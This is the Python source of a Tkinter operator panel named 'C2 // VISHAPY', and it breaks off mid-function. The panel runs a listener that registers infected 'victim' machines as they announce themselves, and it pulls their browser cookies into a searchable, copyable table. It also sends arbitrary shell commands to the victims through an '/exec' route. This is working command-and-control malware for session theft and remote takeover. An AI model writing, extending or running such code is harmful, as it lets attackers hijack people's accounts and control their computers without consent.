import json
import threading
import time
import tkinter as tk
import tkinter.font as tkfont
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from tkinter import messagebox, ttk
import urllib.request
import urllib.error

# ── config ────────────────────────────────────────────────────────────────────

PORTA_LISTEN = 3000      
TOKEN        = "vishapy"  
TIMEOUT      = 10         
TICK_MS      = 2000
SALVAR_DIR   = Path("sessoes")
BASE_DIR     = Path(__file__).resolve().parent
BANNER       = BASE_DIR / "banner.png"

# ── paleta ────────────────────────────────────────────────────────────────────

BG_BLACK      = "#000000"
PANEL_BLACK   = "#06060B"
CARD_BG       = "#0B0B14"
CARD_ACTIVE   = "#150A26"
TAB_ACTIVE    = "#190C2E"
BLUE          = "#38BDF8"
INDIGO        = "#6366F1"
PURPLE        = "#8B5CF6"
PURPLE_BRIGHT = "#A855F7"
DANGER        = "#F43F5E"
SUCCESS       = "#22C55E"
TEXT_LIGHT    = "#F8FAFC"
TEXT_MUTED    = "#94A3B8"
BORDER_DIM    = "#1E293B"
FONT_MONO     = "Courier New"

# ── estado global ─────────────────────────────────────────────────────────────

sessoes: dict[str, dict] = {}   # chave = "hostname|usuario"
_lock = threading.Lock()

# ── chave de deduplicacao ─────────────────────────────────────────────────────

def _chave(hostname: str, usuario: str) -> str:
    return f"{(hostname or '?').strip().lower()}|{(usuario or '?').strip().lower()}"

# ── persistencia ──────────────────────────────────────────────────────────────

def _fname(key: str) -> Path:
    safe = key.replace("|","_").replace("/","_").replace("\\","_")
    return SALVAR_DIR / f"{safe}.json"

def _salvar(key: str):
    SALVAR_DIR.mkdir(exist_ok=True)
    with _lock:
        d = dict(sessoes.get(key, {}))
    with open(_fname(key), "w", encoding="utf-8") as f:
        json.dump(d, f, indent=2, ensure_ascii=False)

def _carregar():
    if not SALVAR_DIR.is_dir():
        return
    for arq in SALVAR_DIR.glob("*.json"):
        try:
            with open(arq, encoding="utf-8") as f:
                d = json.load(f)
            key = d.get("key") or _chave(d.get("hostname","?"), d.get("usuario","?"))
            d["key"]    = key
            d["online"] = False
            with _lock:
                sessoes[key] = d
        except Exception:
            pass

# ── requisicoes para a vitima─────────────────────────────────────────

def _url_vitima(key: str, rota: str) -> str:
    with _lock:
        s = sessoes.get(key, {})
    ip    = s.get("ip_local") or s.get("ip", "")
    porta = s.get("porta", 4444)
    return f"http://{ip}:{porta}{rota}?t={TOKEN}"

def _get_vitima(key: str, rota: str) -> dict | None:
    try:
        url = _url_vitima(key, rota)
        req = urllib.request.Request(url)
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return json.loads(r.read().decode())
    except Exception:
        return None

def _exec_vitima(key: str, cmd: str) -> str:
    try:
        import urllib.parse
        url = _url_vitima(key, "/exec") + "&cmd=" + urllib.parse.quote(cmd)
        req = urllib.request.Request(url)
        with urllib.request.urlopen(req, timeout=30) as r:
            data = json.loads(r.read().decode())
            return data.get("saida", "")
    except Exception as e:
        return f"erro de conexao: {e}"

def _ping_vitima(key: str) -> bool:
    return _get_vitima(key, "/ping") is not None

def _fetch_cookies(key: str) -> list:
    data = _get_vitima(key, "/cookies")
    if data and "cookies" in data:
        return data["cookies"]
    return []

# ── servidor HTTP (recebe /anunciar da payload) ───────────────────────────────

class Handler(BaseHTTPRequestHandler):
    def _body(self) -> dict:
        n = int(self.headers.get("Content-Length", 0))
        return json.loads(self.rfile.read(n).decode()) if n else {}

    def _resp(self, body: dict, status=200):
        raw = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_POST(self):
        try:
            if self.path != "/anunciar":
                return self._resp({"erro": "?"}, 404)
            c   = self._body()
            tok = c.get("t", "")
            if tok != TOKEN:
                return self._resp({"erro": "token"}, 403)

            host  = c.get("hostname", self.client_address[0])
            user  = c.get("usuario",  "?")
            key   = _chave(host, user)

            with _lock:
                s = sessoes.get(key)
                agora = time.time()
                if s is None:
                    sessoes[key] = {
                        "key": key,
                        "ip":          self.client_address[0],
                        "ip_local":    c.get("ip",  self.client_address[0]),
                        "ip_publico":  c.get("publico", "?"),
                        "porta":       int(c.get("porta", 4444)),
                        "hostname":    host,
                        "usuario":     user,
                        "os":          c.get("os", "?"),
                        "versao":      c.get("versao", "?"),
                        "maquina":     c.get("maquina", "?"),
                        "admin":       c.get("admin", False),
                        "cookies":     [],
                        "historico":   [],
                        "online":      True,
                        "visto":       agora,
                        "conexoes":    1,
                        "primeiro":    agora,
                    }
                    novo = True
                else:
                    # reconexao — atualiza sem duplicar
                    s.update(
                        ip=self.client_address[0],
                        ip_local=c.get("ip", s["ip_local"]),
                        ip_publico=c.get("publico", s.get("ip_publico","?")),
                        porta=int(c.get("porta", s["porta"])),
                        os=c.get("os", s["os"]),
                        versao=c.get("versao", s.get("versao","?")),
                        admin=c.get("admin", s.get("admin",False)),
                        online=True,
                        visto=agora,
                    )
                    s["conexoes"] = s.get("conexoes", 0) + 1
                    novo = False

            self._resp({"ok": True})

            # busca cookies em background so na primeira conexao
            if novo:
                threading.Thread(target=self._fetch_bg, args=(key,), daemon=True).start()

        except Exception as e:
            self._resp({"erro": str(e)}, 500)

    def _fetch_bg(self, key: str):
        """Busca cookies e info da vitima logo apos primeiro anuncio."""
        time.sleep(1)  # da um segundo para a vitima estabilizar
        cookies = _fetch_cookies(key)
        info    = _get_vitima(key, "/info") or {}
        with _lock:
            if key in sessoes:
                if cookies:
                    sessoes[key]["cookies"] = cookies
                for campo in ("versao","maquina","admin","ip_publico"):
                    if campo in info:
                        sessoes[key][campo] = info[campo]
        _salvar(key)

    def log_message(self, *_): pass

def _start_srv():
    srv = HTTPServer(("0.0.0.0", PORTA_LISTEN), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv

# ── helpers visuais ───────────────────────────────────────────────────────────

def _mix(c1, c2, t):
    t = max(0.0, min(1.0, t))
    a = tuple(int(c1[i:i+2], 16) for i in (1,3,5))
    b = tuple(int(c2[i:i+2], 16) for i in (1,3,5))
    return "#%02x%02x%02x" % tuple(round(x+(y-x)*t) for x,y in zip(a,b))

class Btn(tk.Canvas):
    def __init__(self, parent, text, color, command, *,
                 filled=False, size=9, padx=14, pady=8):
        self.color=color; self.filled=filled; self.command=command
        self.label=text.upper(); self.fspec=(FONT_MONO,size,"bold")
        m = tkfont.Font(font=self.fspec)
        w = m.measure(f"[ {self.label} ]")+padx*2
        h = m.metrics("linespace")+pady*2
        self.base = parent.cget("bg")
        super().__init__(parent, width=w, height=h, bg=self.base,
                         highlightthickness=0, bd=0, cursor="hand2")
        self._fill   = color if filled else self.base
        self._border = color if filled else BORDER_DIM
        self._fg     = BG_BLACK if filled else color
        self._hot    = False
        self._paint()
        self.bind("<Enter>",           lambda _: self._state(True))
        self.bind("<Leave>",           lambda _: self._state(False))
        self.bind("<Button-1>",        lambda _: self._state(True, press=True))
        self.bind("<ButtonRelease-1>", self._click)

    def _targets(self, hot, press):
        if self.filled:
            if press: return _mix(self.color,BG_BLACK,.30), self.color, BG_BLACK
            if hot:   return _mix(self.color,"#FFFFFF",.18), "#FFFFFF", BG_BLACK
            return self.color, self.color, BG_BLACK
        if press: return _mix(self.base,self.color,.34), self.color, TEXT_LIGHT
        if hot:   return _mix(self.base,self.color,.16), self.color, self.color
        return self.base, BORDER_DIM, self.color

    def _state(self, hot, press=False):
        self._hot=hot; s=(self._fill,self._border,self._fg); t=self._targets(hot,press)
        def step(i):
            if not self.winfo_exists(): return
            r=i/4
            self._fill,self._border,self._fg=(_mix(s[0],t[0],r),_mix(s[1],t[1],r),_mix(s[2],t[2],r))
            self._paint()
            if i<4: self.after(12,lambda:step(i+1))
        step(1)

    def _click(self, _):
        self._state(True)
        if self.command: self.command()

    def _paint(self):
        self.delete("all")
        w,h = int(self["width"]),int(self["height"])
        self.create_rectangle(1,1,w-1,h-1,outline=self._border,fill=self._fill)
        tick = self.color if (self._hot or self.filled) else BORDER_DIM
        for x,y,dx,dy in ((1,1,1,1),(w-1,1,-1,1),(1,h-1,1,-1),(w-1,h-1,-1,-1)):
            self.create_line(x,y,x+5*dx,y,fill=tick)
            self.create_line(x,y,x,y+5*dy,fill=tick)
        self.create_text(w//2,h//2,text=f"[ {self.label} ]",font=self.fspec,fill=self._fg)

    def set_text(self, t): self.label=t.upper(); self._paint()
    def recolor(self, color, filled=True):
        self.color=color; self.filled=filled
        self._fill=color if filled else self.base
        self._border=color if filled else BORDER_DIM
        self._fg=BG_BLACK if filled else color
        self._paint()

def scroller(parent):
    wrap=tk.Frame(parent,bg=PANEL_BLACK)
    canvas=tk.Canvas(wrap,bg=PANEL_BLACK,highlightthickness=0,bd=0)
    bar=tk.Scrollbar(wrap,orient="vertical",command=canvas.yview)
    inner=tk.Frame(canvas,bg=PANEL_BLACK)
    win=canvas.create_window((0,0),window=inner,anchor="nw")
    canvas.configure(yscrollcommand=bar.set)
    inner.bind("<Configure>",lambda _:canvas.configure(scrollregion=canvas.bbox("all")))
    canvas.bind("<Configure>",lambda e:canvas.itemconfigure(win,width=e.width))
    bar.pack(side="right",fill="y"); canvas.pack(side="left",fill="both",expand=True)
    def wheel(e):
        if   getattr(e,"num",None)==4: canvas.yview_scroll(-1,"units")
        elif getattr(e,"num",None)==5: canvas.yview_scroll( 1,"units")
        elif getattr(e,"delta",0):     canvas.yview_scroll(int(-e.delta/120),"units")
    canvas.bind("<Enter>",lambda _:canvas.bind_all("<MouseWheel>",wheel))
    canvas.bind("<Enter>",lambda _:canvas.bind_all("<Button-4>",wheel),add="+")
    canvas.bind("<Enter>",lambda _:canvas.bind_all("<Button-5>",wheel),add="+")
    return wrap, inner

def section(parent, text):
    return tk.Label(parent,text=f"// {text.upper()}",font=(FONT_MONO,9,"bold"),
                    fg=PURPLE_BRIGHT,bg=PANEL_BLACK,anchor="w")

# ── painel principal ──────────────────────────────────────────────────────────

ABAS = ["Sessions","Cookies","Terminal","Sistema"]

class C2App:
    def __init__(self, root: tk.Tk):
        self.root=root; self.root.title("C2 // VISHAPY")
        self.root.geometry("1340x860"); self.root.minsize(1050,700)
        self.root.configure(bg=BG_BLACK)
        self._srv=None; self._key=None; self._aba="Sessions"
        self._pulse=False; self._filtro=tk.StringVar()
        self._cmd_var=tk.StringVar(); self._status=tk.StringVar(value="pronto")
        self._shell_sig=None; self._sess_cards={}; self._sess_inner=None

        self._ttk_style(); self._build()
        self.root.after(500,  self._blink)
        self.root.after(TICK_MS, self._tick)

    def _ttk_style(self):
        s=ttk.Style()
        try: s.theme_use("clam")
        except: pass
        s.configure("C.Treeview",background=CARD_BG,fieldbackground=CARD_BG,
                    foreground=TEXT_LIGHT,rowheight=24,font=(FONT_MONO,10))
        s.configure("C.Treeview.Heading",background=PANEL_BLACK,
                    foreground=PURPLE_BRIGHT,relief="flat",font=(FONT_MONO,9,"bold"))
        s.map("C.Treeview",
              background=[("selected",TAB_ACTIVE)],
              foreground=[("selected",BLUE)])

    # ── layout ────────────────────────────────────────────────────────────────

    def _build(self):
        # topo
        topo=tk.Frame(self.root,bg=PANEL_BLACK,
                      highlightbackground=INDIGO,highlightthickness=1,padx=16,pady=10)
        topo.pack(fill="x",padx=14,pady=(12,8))
        if BANNER.exists():
            try:
                img=tk.PhotoImage(file=str(BANNER))
                f=max(1,img.height()//48); img=img.subsample(f,f)
                self._bimg=img
                tk.Label(topo,image=self._bimg,bg=PANEL_BLACK).pack(side="left",padx=(0,14))
            except Exception: self._title(topo)
        else: self._title(topo)

        stats=tk.Frame(topo,bg=PANEL_BLACK); stats.pack(side="right")
        self._v_online=tk.StringVar(value="0"); self._v_hosts=tk.StringVar(value="0")
        for var,lbl,cor in ((self._v_online,"ONLINE",SUCCESS),(self._v_hosts,"HOSTS",BLUE)):
            chip=tk.Frame(stats,bg=PANEL_BLACK,padx=14); chip.pack(side="right")
            tk.Label(chip,textvariable=var,font=(FONT_MONO,18,"bold"),fg=cor,bg=PANEL_BLACK).pack()
            tk.Label(chip,text=lbl,font=(FONT_MONO,7,"bold"),fg=TEXT_MUTED,bg=PANEL_BLACK).pack()

        # corpo
        corpo=tk.Frame(self.root,bg=BG_BLACK)
        corpo.pack(fill="both",expand=True,padx=14,pady=(0,8))
        self.centro=tk.Frame(corpo,bg=PANEL_BLACK,
                             highlightbackground=INDIGO,highlightthickness=1)
        self.centro.pack(side="left",fill="both",expand=True,padx=(0,10))
        self._build_sidebar(corpo)

        # rodape
        rod=tk.Frame(self.root,bg=PANEL_BLACK,
                     highlightbackground=BORDER_DIM,highlightthickness=1,padx=14,pady=5)
        rod.pack(fill="x",padx=14,pady=(0,10))
        tk.Label(rod,textvariable=self._status,font=(FONT_MONO,9),
                 fg=TEXT_MUTED,bg=PANEL_BLACK,anchor="w").pack(fill="x")

        self._render_centro()

    def _title(self, p):
        tk.Label(p,text="C2 // VISHAPY",font=(FONT_MONO,15,"bold"),
                 fg=PURPLE_BRIGHT,bg=PANEL_BLACK).pack(side="left")

    # ── sidebar ───────────────────────────────────────────────────────────────

    def _build_sidebar(self, parent):
        side=tk.Frame(parent,bg=PANEL_BLACK,width=230,
                      highlightbackground=PURPLE,highlightthickness=1,padx=10,pady=12)
        side.pack(side="right",fill="y"); side.pack_propagate(False)
        section(side,"navegacao").pack(fill="x",pady=(0,10))
        self._aba_btns={}
        for nome in ABAS:
            h=tk.Frame(side,bg=PANEL_BLACK); h.pack(fill="x",pady=2)
            acc=tk.Frame(h,bg=PANEL_BLACK,width=3); acc.pack(side="left",fill="y")
            btn=tk.Button(h,text=f"  {nome.upper()}",font=(FONT_MONO,10,"bold"),
                          fg=TEXT_MUTED,bg=PANEL_BLACK,activebackground=TAB_ACTIVE,
                          activeforeground=PURPLE_BRIGHT,relief="flat",bd=0,
                          anchor="w",padx=10,pady=10,cursor="hand2",
                          command=lambda n=nome: self._mudar_aba(n))
            btn.pack(side="left",fill="x",expand=True)
            btn.bind("<Enter>",lambda _,b=btn:b.configure(bg=TAB_ACTIVE))
            btn.bind("<Leave>",lambda _,b=btn,n=nome:b.configure(
                bg=TAB_ACTIVE if n==self._aba else PANEL_BLACK))
            self._aba_btns[nome]={"btn":btn,"accent":acc}

        tk.Frame(side,bg=BORDER_DIM,height=1).pack(fill="x",pady=14)
        section(side,"listener").pack(fill="x",pady=(0,8))
        box=tk.Frame(side,bg=CARD_BG,highlightbackground=PURPLE,highlightthickness=1,
                     padx=12,pady=10); box.pack(fill="x")
        topo_box=tk.Frame(box,bg=CARD_BG); topo_box.pack(fill="x",pady=(0,8))
        self._dot=tk.Label(topo_box,text="●",font=(FONT_MONO,13,"bold"),
                           fg=BORDER_DIM,bg=CARD_BG); self._dot.pack(side="left")
        tk.Label(topo_box,text=" C2 SERVER",font=(FONT_MONO,9,"bold"),
                 fg=TEXT_LIGHT,bg=CARD_BG).pack(side="left")
        self._srv_btn=Btn(box,"start",SUCCESS,self._toggle_srv,filled=True)
        self._srv_btn.pack(fill="x")
        self._srv_lbl=tk.Label(box,text="OFFLINE",font=(FONT_MONO,9),
                                fg=TEXT_MUTED,bg=CARD_BG,anchor="w",justify="left")
        self._srv_lbl.pack(fill="x",pady=(6,0))
        self._refresh_aba_btns()

    def _refresh_aba_btns(self):
        for nome,refs in self._aba_btns.items():
            ativo=nome==self._aba
            refs["accent"].configure(bg=PURPLE_BRIGHT if ativo else PANEL_BLACK)
            refs["btn"].configure(fg=PURPLE_BRIGHT if ativo else TEXT_MUTED,
                                  bg=TAB_ACTIVE    if ativo else PANEL_BLACK)

    def _mudar_aba(self, nome):
        self._aba=nome; self._refresh_aba_btns(); self._render_centro()

    # ── centro ────────────────────────────────────────────────────────────────

    def _clear(self):
        for w in self.centro.winfo_children(): w.destroy()

    def _render_centro(self):
        self._clear()
        {"Sessions":self._view_sessions,"Cookies":self._view_cookies,
         "Terminal":self._view_terminal,"Sistema":self._view_sistema}[self._aba]()

    # ── sessions ──────────────────────────────────────────────────────────────

    def _view_sessions(self):
        p=self.centro; self._sess_cards={}
        cab=tk.Frame(p,bg=PANEL_BLACK,padx=16,pady=12); cab.pack(fill="x")
        tk.Label(cab,text="CONNECTED HOSTS",font=(FONT_MONO,14,"bold"),
                 fg=BLUE,bg=PANEL_BLACK,anchor="w").pack(side="left")
        Btn(cab,"Refresh",PURPLE_BRIGHT,self._refresh_sessions).pack(side="right")
        tk.Frame(p,bg=BORDER_DIM,height=1).pack(fill="x")
        wrap,self._sess_inner=scroller(p)
        wrap.pack(fill="both",expand=True,padx=16,pady=12)
        self._sess_inner.columnconfigure(0,weight=1)
        self._sess_empty=tk.Label(self._sess_inner,
            text="// nenhum host — suba o listener e rode a payload",
            font=(FONT_MONO,11),fg=TEXT_MUTED,bg=PANEL_BLACK,anchor="w")
        self._refresh_sessions()

    def _refresh_sessions(self):
        if not self._sess_inner or not self._sess_inner.winfo_exists(): return
        with _lock: snap={k:dict(v) for k,v in sessoes.items()}
        # remove cards obsoletos
        for key in list(self._sess_cards):
            if key not in snap:
                self._sess_cards[key].destroy(); del self._sess_cards[key]
        # cria ou atualiza
        for i,(key,s) in enumerate(snap.items()):
            if key in self._sess_cards:
                card=self._sess_cards[key]
                card.grid(row=i,column=0,sticky="ew",pady=4)
                self._update_card(card,s)
            else:
                card=self._make_card(self._sess_inner,i,key,s)
                self._sess_cards[key]=card
        if snap: self._sess_empty.grid_forget()
        else:    self._sess_empty.grid(row=0,column=0,sticky="ew",pady=20)

    def _make_card(self, parent, row, key, s) -> tk.Frame:
        online=s.get("online",False)
        card=tk.Frame(parent,bg=CARD_BG,
                      highlightbackground=INDIGO if online else BORDER_DIM,
                      highlightthickness=1)
        card.grid(row=row,column=0,sticky="ew",pady=4)

        bar=tk.Frame(card,bg=SUCCESS if online else TEXT_MUTED,width=4)
        bar.pack(side="left",fill="y")
        inner=tk.Frame(card,bg=CARD_BG,padx=14,pady=12)
        inner.pack(side="left",fill="x",expand=True)

        l1=tk.Frame(inner,bg=CARD_BG); l1.pack(fill="x")
        dot=tk.Label(l1,text="●",font=(FONT_MONO,12,"bold"),
                     fg=SUCCESS if online else TEXT_MUTED,bg=CARD_BG)
        dot.pack(side="left",padx=(0,6))
        tk.Button(l1,text=s.get("hostname","?"),font=(FONT_MONO,13,"bold"),
                  fg=BLUE,bg=CARD_BG,activebackground=CARD_ACTIVE,
                  activeforeground=PURPLE_BRIGHT,relief="flat",bd=0,
                  anchor="w",cursor="hand2",
                  command=lambda k=key:self._abrir(k)).pack(side="left")
        badge=tk.Label(l1,text=f"  [{'ONLINE' if online else 'OFFLINE'}]",
                       font=(FONT_MONO,9,"bold"),
                       fg=SUCCESS if online else TEXT_MUTED,bg=CARD_BG)
        badge.pack(side="left",padx=(6,0))

        info_text = self._info_text(s)
        info=tk.Label(inner,text=info_text,font=(FONT_MONO,9),
                      fg=TEXT_MUTED,bg=CARD_BG,anchor="w")
        info.pack(fill="x",pady=(4,0))

        btns=tk.Frame(card,bg=CARD_BG,padx=10,pady=12); btns.pack(side="right")
        Btn(btns,"abrir",BLUE,lambda k=key:self._abrir(k),
            filled=True,size=8,pady=6).pack(pady=(0,5))
        Btn(btns,"atualizar",PURPLE_BRIGHT,lambda k=key:self._atualizar_cookies(k),
            size=8,pady=6).pack(pady=(0,5))
        Btn(btns,"excluir",DANGER,lambda k=key:self._excluir(k),
            size=8,pady=6).pack()

        card._refs={"bar":bar,"dot":dot,"badge":badge,"info":info,
                    "highlight":card}
        return card

    def _info_text(self, s):
        return (f"{s.get('ip_local','?')}  ·  {s.get('usuario','?')}  ·  "
                f"{s.get('os','?')}  ·  {len(s.get('cookies',[]))} cookies  ·  "
                f"{'admin' if s.get('admin') else 'user'}  ·  "
                f"{s.get('conexoes',1)} conexao(oes)")

    def _update_card(self, card, s):
        refs=getattr(card,"_refs",None)
        if not refs: return
        online=s.get("online",False)
        card.configure(highlightbackground=INDIGO if online else BORDER_DIM)
        refs["bar"].configure(bg=SUCCESS if online else TEXT_MUTED)
        refs["dot"].configure(fg=SUCCESS if online else TEXT_MUTED)
        refs["badge"].configure(text=f"  [{'ONLINE' if online else 'OFFLINE'}]",
                                fg=SUCCESS if online else TEXT_MUTED)
        refs["info"].configure(text=self._info_text(s))

    def _abrir(self, key):
        self._key=key; self._mudar_aba("Cookies")

    def _excluir(self, key):
        if not messagebox.askyesno("excluir",f"Remover '{key}'?"): return
        with _lock: sessoes.pop(key,None)
        p=_fname(key)
        if p.exists(): p.unlink()
        if self._key==key: self._key=None; self._mudar_aba("Sessions")
        else: self._refresh_sessions()
        self.status(f"removido: {key}")

    def _atualizar_cookies(self, key):
        self.status(f"buscando cookies de {key}...")
        def worker():
            cookies=_fetch_cookies(key)
            with _lock:
                if key in sessoes and cookies:
                    sessoes[key]["cookies"]=cookies
            _salvar(key)
            self.root.after(0,lambda:self.status(f"{len(cookies)} cookies atualizados"))
            self.root.after(0,self._refresh_sessions)
        threading.Thread(target=worker,daemon=True).start()

    # ── header de sessao aberta ───────────────────────────────────────────────

    def _header(self, parent):
        with _lock: s=dict(sessoes.get(self._key,{}))
        online=s.get("online",False)
        cab=tk.Frame(parent,bg=PANEL_BLACK,padx=16,pady=12); cab.pack(fill="x")
        esq=tk.Frame(cab,bg=PANEL_BLACK); esq.pack(side="left")
        tk.Label(esq,text="●",font=(FONT_MONO,13,"bold"),
                 fg=SUCCESS if online else TEXT_MUTED,bg=PANEL_BLACK).pack(side="left")
        tk.Label(esq,text=f"  {s.get('hostname','?')}",
                 font=(FONT_MONO,14,"bold"),fg=BLUE,bg=PANEL_BLACK).pack(side="left")
        tk.Label(esq,text=f"  ·  {s.get('ip_local','?')}  ·  {s.get('usuario','?')}",
                 font=(FONT_MONO,10),fg=TEXT_MUTED,bg=PANEL_BLACK).pack(side="left")
        d=tk.Frame(cab,bg=PANEL_BLACK); d.pack(side="right")
        Btn(d,"← sessions",TEXT_MUTED,
            lambda:self._mudar_aba("Sessions"),size=8,pady=6).pack(side="left",padx=(0,8))
        Btn(d,"excluir",DANGER,lambda:self._excluir(self._key),
            size=8,pady=6).pack(side="left")
        tk.Frame(parent,bg=BORDER_DIM,height=1).pack(fill="x")

    def _guard(self):
        if not self._key or self._key not in sessoes:
            self._clear()
            tk.Label(self.centro,text="// selecione uma sessao em Sessions",
                     font=(FONT_MONO,12),fg=TEXT_MUTED,bg=PANEL_BLACK).pack(expand=True)
            return False
        return True

    # ── aba cookies ───────────────────────────────────────────────────────────

    def _view_cookies(self):
        if not self._guard(): return
        p=self.centro; self._header(p)
        with _lock: cookies=list(sessoes.get(self._key,{}).get("cookies",[]))

        tools=tk.Frame(p,bg=PANEL_BLACK,padx=16,pady=10); tools.pack(fill="x")
        entry=tk.Entry(tools,textvariable=self._filtro,font=(FONT_MONO,11),
                       bg=CARD_BG,fg=BLUE,insertbackground=PURPLE_BRIGHT,
                       highlightbackground=BORDER_DIM,highlightthickness=1,
                       relief="flat",width=38)
        entry.pack(side="left",ipady=7,padx=(0,8))
        entry.bind("<KeyRelease>",lambda _:self._fill_tree(cookies))
        Btn(tools,"atualizar",PURPLE_BRIGHT,
            lambda:self._atualizar_e_recarregar()).pack(side="left")
        Btn(tools,"copiar sel",BLUE,self._copiar_sel,
            filled=True).pack(side="left",padx=(5,0))
        Btn(tools,"copiar tudo",TEXT_MUTED,
            lambda:self._copiar_todos(cookies)).pack(side="left",padx=(5,0))

        self._v_count=tk.Label(p,text="",font=(FONT_MONO,9),
                                fg=TEXT_MUTED,bg=PANEL_BLACK,anchor="w",padx=16)
        self._v_count.pack(fill="x")

        split=tk.Frame(p,bg=PANEL_BLACK); split.pack(fill="both",expand=True,padx=16,pady=(6,12))

        wt=tk.Frame(split,bg=CARD_BG,highlightbackground=BORDER_DIM,highlightthickness=1)
        wt.pack(side="left",fill="both",expand=True)
        self._tree=ttk.Treeview(wt,columns=("nav","domain","name","value"),
                                 show="headings",style="C.Treeview",selectmode="browse")
        for col,txt,w in (("nav","NAVEGADOR",110),("domain","DOMAIN",200),
                           ("name","NOME",160),("value","VALOR",320)):
            self._tree.heading(col,text=txt)
            self._tree.column(col,width=w,stretch=(col=="value"))
        self._tree.tag_configure("par",background=CARD_BG)
        self._tree.tag_configure("imp",background=CARD_ACTIVE)
        sb=tk.Scrollbar(wt,orient="vertical",command=self._tree.yview)
        self._tree.configure(yscrollcommand=sb.set)
        sb.pack(side="right",fill="y"); self._tree.pack(fill="both",expand=True)
        self._tree.bind("<<TreeviewSelect>>",lambda _:self._show_detail())
        self._tree.bind("<Double-1>",lambda _:self._copiar_sel())

        drawer=tk.Frame(split,bg=CARD_BG,highlightbackground=BORDER_DIM,
                        highlightthickness=1,padx=10,pady=10,width=280)
        drawer.pack(side="left",fill="y",padx=(10,0)); drawer.pack_propagate(False)
        tk.Label(drawer,text="// DETALHE",font=(FONT_MONO,9,"bold"),
                 fg=PURPLE_BRIGHT,bg=CARD_BG,anchor="w").pack(fill="x",pady=(0,6))
        self._detail=tk.Text(drawer,bg=PANEL_BLACK,fg=TEXT_LIGHT,font=(FONT_MONO,9),
                              relief="flat",padx=8,pady=8,wrap="word",
                              highlightbackground=BORDER_DIM,highlightthickness=1,
                              state="disabled")
        self._detail.pack(fill="both",expand=True)
        Btn(drawer,"copiar cookie",BLUE,self._copiar_sel,
            filled=True).pack(fill="x",pady=(8,0))
        self._fill_tree(cookies)

    def _fill_tree(self, cookies):
        termo=self._filtro.get().strip().lower()
        self._tree.delete(*self._tree.get_children())
        exib=0
        for c in cookies:
            if termo and termo not in c.get("domain","").lower() \
                     and termo not in c.get("name","").lower(): continue
            tag="par" if exib%2==0 else "imp"
            self._tree.insert("","end",tags=(tag,),values=(
                c.get("navegador","?"),c.get("domain",""),
                c.get("name",""),(c.get("value") or "")[:300]))
            exib+=1
        self._v_count.configure(text=f"{exib} / {len(cookies)} cookies")

    def _show_detail(self):
        sel=self._tree.selection()
        if not sel: return
        vals=self._tree.item(sel[0])["values"]
        txt=json.dumps({"navegador":vals[0],"domain":vals[1],
                        "name":vals[2],"value":vals[3]},indent=2,ensure_ascii=False)
        self._detail.configure(state="normal")
        self._detail.delete("1.0","end"); self._detail.insert("1.0",txt)
        self._detail.configure(state="disabled")

    def _copiar_sel(self):
        if not hasattr(self,"_tree"): return
        sel=self._tree.selection()
        if not sel: return
        vals=self._tree.item(sel[0])["values"]
        self.copy_text(f"{vals[2]}={vals[3]}",f"copiado: {vals[2]}")

    def _copiar_todos(self, cookies):
        termo=self._filtro.get().strip().lower()
        f=[c for c in cookies if not termo
           or termo in c.get("domain","").lower()
           or termo in c.get("name","").lower()]
        self.copy_text(json.dumps(f,indent=2,ensure_ascii=False),f"{len(f)} cookies copiados")

    def _atualizar_e_recarregar(self):
        if not self._key: return
        self.status("buscando cookies...")
        def worker():
            cookies=_fetch_cookies(self._key)
            with _lock:
                if self._key in sessoes and cookies:
                    sessoes[self._key]["cookies"]=cookies
            _salvar(self._key)
            self.root.after(0,lambda:self._mudar_aba("Cookies"))
        threading.Thread(target=worker,daemon=True).start()

    # ── aba terminal ──────────────────────────────────────────────────────────

    def _view_terminal(self):
        if not self._guard(): return
        p=self.centro; self._header(p)

        wrap=tk.Frame(p,bg=CARD_BG,highlightbackground=BORDER_DIM,highlightthickness=1)
        wrap.pack(fill="both",expand=True,padx=16,pady=(10,8))
        self._term_out=tk.Text(wrap,bg=CARD_BG,fg=TEXT_LIGHT,font=(FONT_MONO,10),
                                relief="flat",padx=10,pady=8,state="disabled",
                                highlightthickness=0,wrap="none")
        sb_y=tk.Scrollbar(wrap,orient="vertical",command=self._term_out.yview)
        sb_x=tk.Scrollbar(wrap,orient="horizontal",command=self._term_out.xview)
        self._term_out.configure(yscrollcommand=sb_y.set,xscrollcommand=sb_x.set)
        sb_y.pack(side="right",fill="y"); sb_x.pack(side="bottom",fill="x")
        self._term_out.pack(fill="both",expand=True)
        self._shell_sig=None; self._refresh_term()

        barra=tk.Frame(p,bg=PANEL_BLACK,padx=16,pady=8); barra.pack(fill="x")
        tk.Label(barra,text="$",font=(FONT_MONO,13,"bold"),
                 fg=SUCCESS,bg=PANEL_BLACK,padx=4).pack(side="left")
        self._cmd_entry=tk.Entry(barra,textvariable=self._cmd_var,
                                  font=(FONT_MONO,11),bg=CARD_BG,fg=SUCCESS,
                                  insertbackground=SUCCESS,
                                  highlightbackground=BORDER_DIM,
                                  highlightthickness=1,relief="flat")
        self._cmd_entry.pack(side="left",fill="x",expand=True,ipady=8,padx=(6,8))
        self._cmd_entry.bind("<Return>",lambda _:self._enviar_cmd())
        self._cmd_entry.focus_set()
        Btn(barra,"enviar",SUCCESS,self._enviar_cmd,filled=True).pack(side="left")
        Btn(barra,"limpar",TEXT_MUTED,self._limpar_hist).pack(side="left",padx=(6,0))

    def _refresh_term(self):
        if not hasattr(self,"_term_out") or not self._term_out.winfo_exists(): return
        with _lock: hist=list(sessoes.get(self._key,{}).get("historico",[]))
        sig=tuple((h["t"],h.get("saida","")) for h in hist)
        if sig==self._shell_sig: return
        self._shell_sig=sig
        self._term_out.configure(state="normal")
        self._term_out.delete("1.0","end")
        if not hist:
            self._term_out.insert("1.0","// terminal pronto — aguardando comandos\n")
        for h in hist:
            ts=time.strftime("%H:%M:%S",time.localtime(h["t"]))
            cmd=h.get("cmd","")
            self._term_out.insert("end",
                f"┌── [{ts}]{' $ '+cmd if cmd else ''}\n"
                f"{h.get('saida','').strip()}\n└{'─'*50}\n\n")
        self._term_out.see("end")
        self._term_out.configure(state="disabled")

    def _enviar_cmd(self):
        cmd=self._cmd_var.get().strip()
        if not cmd or not self._key: return
        self._cmd_var.set("")
        # registra localmente como "aguardando"
        with _lock:
            sessoes[self._key]["historico"].append(
